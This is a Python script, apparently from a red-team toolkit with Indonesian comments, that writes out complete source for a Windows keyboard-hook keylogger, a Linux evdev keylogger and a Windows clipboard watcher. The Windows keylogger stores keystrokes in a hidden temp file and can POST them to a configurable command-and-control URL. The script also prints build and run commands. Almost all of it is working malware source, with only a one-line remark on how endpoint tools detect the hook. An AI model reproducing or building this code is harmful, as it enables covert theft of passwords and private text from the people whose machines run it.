#!/usr/bin/env python3
"""keylogger-development - keystroke capture generator.

Writes real, compilable sources:
  win-keylogger.c   WH_KEYBOARD_LL hook, buffered file writes, optional HTTP beacon
  linux-keylogger.py evdev read loop with fallback to /dev/input
  win-clipboard.c   clipboard watcher
Nothing is compiled or executed here; `--out DIR` is all it does.
"""
import argparse
import os
import sys

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log

WIN_C = r'''/* keylogger: low-level keyboard hook, buffered, optional beacon */
#include <windows.h>
#include <stdio.h>
#include <string.h>
#include <winhttp.h>

#define LOGFILE "C:\\Windows\\Temp\\.k.log"
static char buf[8192];
static size_t blen = 0;
static const char *C2 = "";          /* isi URL kalau mau beacon */

static void flushfile(void) {
    FILE *f = fopen(LOGFILE, "ab");
    if (f) { fwrite(buf, 1, blen, f); fclose(f); }
    blen = 0;
}

static void beacon(void) {
    if (!C2[0]) return;
    HINTERNET h = WinHttpOpen(L"x", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                              WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    URL_COMPONENTS uc = { sizeof(uc) };
    wchar_t host[256] = {0}, path[1024] = {0};
    uc.lpszHostName = host; uc.dwHostNameLength = 255;
    uc.lpszUrlPath = path; uc.dwUrlPathLength = 1023;
    wchar_t wc2[512]; MultiByteToWideChar(CP_UTF8, 0, C2, -1, wc2, 511);
    WinHttpCrackUrl(wc2, 0, 0, &uc);
    HINTERNET c = WinHttpConnect(h, host, uc.nPort, 0);
    HINTERNET r = WinHttpOpenRequest(c, L"POST", path, NULL, NULL, NULL, 0);
    WinHttpSendRequest(r, L"Content-Type: application/octet-stream", -1L,
                       buf, (DWORD)blen, (DWORD)blen, 0);
    WinHttpReceiveResponse(r, NULL);
    WinHttpCloseHandle(r); WinHttpCloseHandle(c); WinHttpCloseHandle(h);
}

static LRESULT CALLBACK Proc(int code, WPARAM w, LPARAM l) {
    if (code == HC_ACTION && (w == WM_KEYDOWN || w == WM_SYSKEYDOWN)) {
        KBDLLHOOKSTRUCT *k = (KBDLLHOOKSTRUCT *)l;
        char out[16] = {0};
        BYTE st[256];
        if (GetKeyboardState(st)) {
            WORD ch; if (ToAscii(k->vkCode, k->scanCode, st, &ch, 0) == 1)
                snprintf(out, sizeof(out), "%c", (char)ch);
            else
                snprintf(out, sizeof(out), "[%02x]", k->vkCode);
            size_t n = strlen(out);
            if (blen + n < sizeof(buf)) { memcpy(buf + blen, out, n); blen += n; }
            if (blen > 2048) { flushfile(); beacon(); }
        }
    }
    return CallNextHookEx(NULL, code, w, l);
}

int main(void) {
    HHOOK h = SetWindowsHookExW(WH_KEYBOARD_LL, Proc, GetModuleHandleW(NULL), 0);
    if (!h) return 1;
    MSG msg;
    while (GetMessageW(&msg, NULL, 0, 0)) { TranslateMessage(&msg); DispatchMessageW(&msg); }
    flushfile();
    return 0;
}
'''

LINUX_PY = r'''#!/usr/bin/env python3
"""keylogger: evdev reader (butuh akses /dev/input)."""
import glob, struct, sys, time

LOG = "/tmp/.k.log"
KEYMAP = {1:"ESC",2:"1",3:"2",4:"3",5:"4",6:"5",7:"6",8:"7",9:"8",10:"9",11:"0",
          14:"BACK",15:"TAB",16:"q",17:"w",18:"e",19:"r",20:"t",21:"y",22:"u",
          23:"i",24:"o",25:"p",28:"ENTER",29:"CTRL",30:"a",31:"s",32:"d",33:"f",
          34:"g",35:"h",36:"j",37:"k",38:"l",42:"SHIFT",44:"z",45:"x",46:"c",
          47:"v",48:"b",49:"n",50:"m",57:"SPACE"}

def devices():
    return [d for d in glob.glob("/dev/input/event*")]

def main():
    ev = devices()[0] if devices() else None
    if not ev:
        sys.exit("tidak ada /dev/input/event* (butuh root atau grup input)")
    with open(ev, "rb") as f, open(LOG, "a") as out:
        while True:
            data = f.read(24)
            if len(data) < 24: break
            _, _, typ, code, val = struct.unpack("llHHI", data)
            if typ == 1 and val == 1 and code in KEYMAP:
                out.write(KEYMAP[code] + " "); out.flush()

main()
'''

WIN_CLIP = r'''/* clipboard watcher */
#include <windows.h>
#include <stdio.h>
#include <string.h>
int main(void) {
    HANDLE h = CreateMutexA(NULL, FALSE, "clipwatch");
    if (GetLastError() == ERROR_ALREADY_EXISTS) return 0;
    char last[4096] = {0};
    for (;;) {
        if (OpenClipboard(NULL)) {
            HANDLE d = GetClipboardData(CF_TEXT);
            if (d && GlobalLock(d)) {
                char *txt = (char *)GlobalLock(d);
                if (txt && strcmp(txt, last)) {
                    strncpy(last, txt, sizeof(last) - 1);
                    FILE *f = fopen("C:\\Windows\\Temp\\.clip.log", "ab");
                    if (f) { fprintf(f, "%s\n---\n", txt); fclose(f); }
                }
                GlobalUnlock(d);
            }
            CloseClipboard();
        }
        Sleep(500);
    }
}
'''


def run(a):
    log.banner("keylogger")
    out = a.out or "."
    os.makedirs(out, exist_ok=True)
    files = {"win-keylogger.c": WIN_C, "win-clipboard.c": WIN_CLIP,
             "linux-keylogger.py": LINUX_PY}
    for name, src in files.items():
        if a.only and name not in a.only:
            continue
        p = os.path.join(out, name)
        open(p, "w").write(src)
        if name.endswith(".py"):
            os.chmod(p, 0o755)
        log.ok(f"{p}  {len(src.splitlines())} baris")

    log.info("build Windows: x86_64-w64-mingw32-gcc win-keylogger.c -o k.exe "
             "-lwinhttp -O2 -s")
    log.info("jalan Linux: sudo ./linux-keylogger.py  (log di /tmp/.k.log)")
    log.info("deteksi: SetWindowsHookExW + GetKeyboardState adalah signature klasik; "
             "EDR juga melihat proses membaca /dev/input tanpa seat aktif")
    return 0


def add_args(p):
    p.add_argument("--out", default="")
    p.add_argument("--only", nargs="*", default=None)


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="keylogger_development", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
